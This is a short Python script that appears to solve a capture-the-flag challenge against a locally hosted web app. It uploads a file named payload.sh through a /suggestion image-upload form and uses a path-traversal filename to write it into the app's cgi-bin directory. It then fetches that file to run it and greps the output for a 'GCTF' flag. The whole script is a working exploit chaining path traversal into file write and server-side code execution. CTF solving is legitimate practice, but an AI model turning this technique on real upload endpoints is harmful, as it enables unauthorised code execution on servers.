import requests
import subprocess
import os

domain = "http://localhost:8081"

# Upload maliciously crafted payload
with open("payload.sh", "rb") as file_to_upload:
    files = {"image": (
        '../../../ink-note-private/cgi-bin/boom.png',
        file_to_upload,
        'image/png'
    )}
    response = requests.post(f"{domain}/suggestion", files=files, data={
        "comment": "a"
    })

# Download binary
bin = requests.get(f"{domain}/cgi-bin/boom.png")
with open("./blog.bin", "wb") as file:
    file.write(bin.content)

# Grep for flag format
result = subprocess.run(["strings blog.bin | grep GCTF"], shell=True, capture_output=True, text=True)
print(f"Flag: {result.stdout.strip()}")

# clean up
os.remove("./blog.bin")
